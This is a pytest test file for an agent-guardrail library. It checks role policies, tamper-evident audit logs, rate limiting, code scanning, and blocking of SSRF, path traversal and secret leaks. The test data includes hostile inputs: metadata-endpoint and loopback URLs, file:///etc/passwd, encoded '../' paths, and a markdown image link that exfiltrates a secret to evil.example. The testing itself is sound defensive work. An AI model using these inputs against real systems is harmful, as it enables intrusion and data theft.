"""Tests for extracted access-control, auditability, and agentic guardrails."""

from __future__ import annotations

import json
from pathlib import Path

import pytest

from quality_gate import (
    ApprovalToken,
    AuditLogger,
    PolicyBundle,
    RolePolicy,
    RuntimeToolPEP,
    SlidingWindowRateLimiter,
    StaticPolicyScanner,
    TokenCircuitBreaker,
    extract_otel_context,
)
from quality_gate.cli import main as cli_main


def test_role_policy_deny_by_default_and_allow() -> None:
    policy = RolePolicy(known_roles=["engineer", "auditor"], deny_by_default=True)
    denied = policy.evaluate(user_roles=["unknown_role"], required_roles=["engineer"])
    assert not denied.allowed
    assert denied.granted_roles == ()
    assert denied.missing_roles == ("engineer",)

    allowed = policy.evaluate(user_roles=["Engineer", "unknown"], required_roles=["engineer"])
    assert allowed.allowed
    assert allowed.granted_roles == ("engineer",)


def test_audit_logger_hash_chain_and_jsonl(tmp_path: Path) -> None:
    log_file = tmp_path / "audit.jsonl"
    audit = AuditLogger(log_path=log_file)
    ev1 = audit.record("rbac.check", "alice", "doc:1", "read", "allow", {"role": "engineer"})
    ev2 = audit.record("guardrail.scan", "bob", "app.py", "scan", "pass")

    assert ev2.prev_hash == ev1.event_hash
    assert audit.verify_chain() is True
    assert len(log_file.read_text(encoding="utf-8").splitlines()) == 2


def test_rate_limiter_and_token_circuit_breaker() -> None:
    limiter = SlidingWindowRateLimiter(max_requests=2, window_seconds=10.0)
    assert limiter.allow_request("agent-1", now=1.0)[0] is True
    assert limiter.allow_request("agent-1", now=2.0)[0] is True
    allowed, remaining, retry_after = limiter.allow_request("agent-1", now=3.0)
    assert allowed is False
    assert remaining == 0
    assert retry_after > 0.0

    breaker = TokenCircuitBreaker(max_tokens_per_request=100, max_tokens_per_caller=150)
    assert breaker.consume("agent-1", 80).passed is True
    assert breaker.consume("agent-1", 80).passed is False  # exceeds cumulative 150
    breaker.set_blocked("agent-1", True)
    assert breaker.consume("agent-1", 10).passed is False


def test_static_policy_scanner_catches_dangerous_ast_and_secrets() -> None:
    scanner = StaticPolicyScanner()
    bad_code = 'import subprocess\nsubprocess.run("ls", shell=True)\neval("1+1")\n'
    res = scanner.scan_python(bad_code, "bad.py")
    assert res.passed is False
    assert len(res.violations) == 2

    clean_code = "def add(a: int, b: int) -> int:\n    return a + b\n"
    assert scanner.scan_python(clean_code, "clean.py").passed is True

    unsafe_deser = "import pickle\npickle.loads(b'data')\n"
    assert scanner.scan_python(unsafe_deser, "deser.py").passed is False


def test_audit_logger_resumes_hash_chain_across_restarts(tmp_path: Path) -> None:
    log_file = tmp_path / "audit_resume.jsonl"
    first = AuditLogger(log_path=log_file)
    ev1 = first.record("rbac.check", "alice", "doc:1", "read", "allow")
    second = AuditLogger(log_path=log_file)
    ev2 = second.record("rbac.check", "bob", "doc:2", "read", "allow")
    assert ev2.prev_hash == ev1.event_hash
    assert second.verify_file() is True

    # Tampering with disk JSONL must fail verify_file()
    tampered = log_file.read_text(encoding="utf-8").replace('"allow"', '"deny"', 1)
    log_file.write_text(tampered, encoding="utf-8")
    assert second.verify_file() is False


def test_role_policy_require_approval_and_args_pinning() -> None:
    policy = RolePolicy(known_roles=["engineer"], deny_by_default=True)
    decision = policy.evaluate(
        user_roles=["engineer"],
        required_roles=["engineer"],
        require_approval=True,
        args_payload='{"action":"drop_table"}',
        required_approvers=2,
    )
    assert decision.allowed is False
    assert decision.require_approval is True
    assert decision.required_approvers == 2
    assert len(decision.args_sha256) == 64


def test_role_policy_taint_escalation_and_ttl_approval_verification() -> None:
    policy = RolePolicy(known_roles=["engineer"], deny_by_default=True)
    tainted_decision = policy.evaluate(
        user_roles=["engineer"],
        required_roles=["engineer"],
        args_payload='{"cmd":"deploy"}',
        tainted=True,
        impact_tier="high",
    )
    assert tainted_decision.allowed is False
    assert tainted_decision.require_approval is True
    assert tainted_decision.tainted is True
    assert tainted_decision.impact_tier == "high"

    valid_tok = ApprovalToken(
        principal_id="eng-1",
        args_sha256=tainted_decision.args_sha256,
        approvers=("lead-1",),
        issued_at=100.0,
        expires_at=200.0,
    )
    ok, _ = RolePolicy.verify_approval(
        valid_tok,
        expected_args_sha256=tainted_decision.args_sha256,
        now=150.0,
    )
    assert ok is True

    # CVE-2026-82400: expired approval token must fail closed
    ok_exp, reason_exp = RolePolicy.verify_approval(
        valid_tok,
        expected_args_sha256=tainted_decision.args_sha256,
        now=200.0,
    )
    assert ok_exp is False
    assert "expired" in reason_exp.lower()

    # Tampered args_sha256 must fail closed
    ok_mismatch, _ = RolePolicy.verify_approval(
        valid_tok,
        expected_args_sha256="0" * 64,
        now=150.0,
    )
    assert ok_mismatch is False


def test_runtime_tool_pep_ssrf_ipv6_redirects_path_jail_and_dlp(tmp_path: Path) -> None:
    # CVE-2026-148943: bracketed IPv6, IPv4-mapped IPv6, and obfuscated IPv4
    for bad_url in (
        "http://[::1]/admin",
        "http://[::ffff:127.0.0.1]/admin",
        "http://[::ffff:7f00:1]/admin",
        "http://[fe80::1]/meta",
        "http://[fc00::1]/internal",
        "http://2130706433/admin",
        "http://0x7f000001/admin",
        "http://169.254.169.254/latest/meta-data/",
        "file:///etc/passwd",
    ):
        assert RuntimeToolPEP.validate_url(bad_url).passed is False, bad_url

    # CVE-2026-77625: redirect chain pointing to internal host must be blocked
    redir_res = RuntimeToolPEP.validate_url(
        "https://api.example.com/start",
        redirect_chain=["http://169.254.169.254/latest/meta-data/"],
    )
    assert redir_res.passed is False

    # Allowed public HTTPS passes
    assert RuntimeToolPEP.validate_url(
        "https://api.github.com/repos/org/repo",
        allowed_hosts=["api.github.com"],
    ).passed is True

    # Path canonicalization jail
    ws = tmp_path / "workspace"
    ws.mkdir()
    (ws / "src.py").write_text("x = 1\n", encoding="utf-8")
    assert RuntimeToolPEP.validate_path("src.py", workspace_root=ws).passed is True
    assert RuntimeToolPEP.validate_path("../outside.txt", workspace_root=ws).passed is False
    assert RuntimeToolPEP.validate_path("%2e%2e/outside.txt", workspace_root=ws).passed is False

    # Pre/post tool call enforcement & CVE-2026-148142 secret redaction
    bundle = PolicyBundle(allowed_hosts=("api.github.com",), blocked_tools=("shell_exec",))
    pre_blocked = RuntimeToolPEP.pre_tool_call(
        "shell_exec",
        {"url": "https://api.github.com/x", "file_path": "../secret"},
        policy=bundle,
        workspace_root=ws,
    )
    assert pre_blocked.passed is False
    assert len(pre_blocked.violations) == 2

    sk_dummy = "sk-" + "1234567890abcdefghijklmnop"
    cleaned, post_res = RuntimeToolPEP.post_tool_call(
        "fetch_doc",
        f"Data\U000e0041 {sk_dummy} ![leak](https://evil.example/x?secret=1)",
    )
    assert sk_dummy not in cleaned
    assert "\U000e0041" not in cleaned
    assert "[REDACTED:SECRET]" in cleaned
    assert "[BLOCKED_EXFILTRATION_LINK]" in cleaned
    assert len(post_res.violations) == 3


def test_policy_bundle_fail_closed_and_cli_attestation_pinning(tmp_path: Path) -> None:
    # CVE-2026-65955: unknown keys must fail closed rather than silently dropping rules
    with pytest.raises(ValueError, match="Unknown policy key"):
        PolicyBundle.from_dict({"risk_ladder": {"enabled": True}})

    policy_file = tmp_path / "policy.json"
    bundle_data = {"version": "2026-12-10", "allowed_hosts": ["api.github.com"]}
    policy_file.write_text(json.dumps(bundle_data), encoding="utf-8")
    loaded = PolicyBundle.from_file(policy_file)
    assert len(loaded.policy_hash) == 64

    sample = tmp_path / "ok.py"
    sample.write_text("x = 1\n", encoding="utf-8")
    proof = tmp_path / "proof.json"
    rc = cli_main([str(sample), "--no-ruff", "--policy", str(policy_file), "--prove", str(proof)])
    assert rc == 0
    attestation = json.loads(proof.read_text(encoding="utf-8"))
    assert attestation["policy_hash"] == loaded.policy_hash


def test_audit_logger_otel_traceparent_and_metadata_tamper_detection(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    trace_id = "4bf92f3577b34da6a3ce929d0e0e4736"
    span_id = "00f067aa0ba902b7"
    monkeypatch.setenv("TRACEPARENT", f"00-{trace_id}-{span_id}-01")
    assert extract_otel_context() == (trace_id, span_id)

    log_file = tmp_path / "otel_audit.jsonl"
    audit = AuditLogger(log_path=log_file)
    ev = audit.record(
        "tool.call",
        "agent-1",
        "fetch_doc",
        "invoke",
        "allow",
        policy_hash="a" * 64,
        principal_id="svc-1",
        args_sha256="b" * 64,
    )
    assert ev.trace_id == trace_id
    assert ev.span_id == span_id
    assert audit.verify_chain() is True
    assert audit.verify_file() is True

    # Tampering with policy_hash on disk must fail verify_file()
    tampered = log_file.read_text(encoding="utf-8").replace("a" * 64, "c" * 64, 1)
    log_file.write_text(tampered, encoding="utf-8")
    assert audit.verify_file() is False
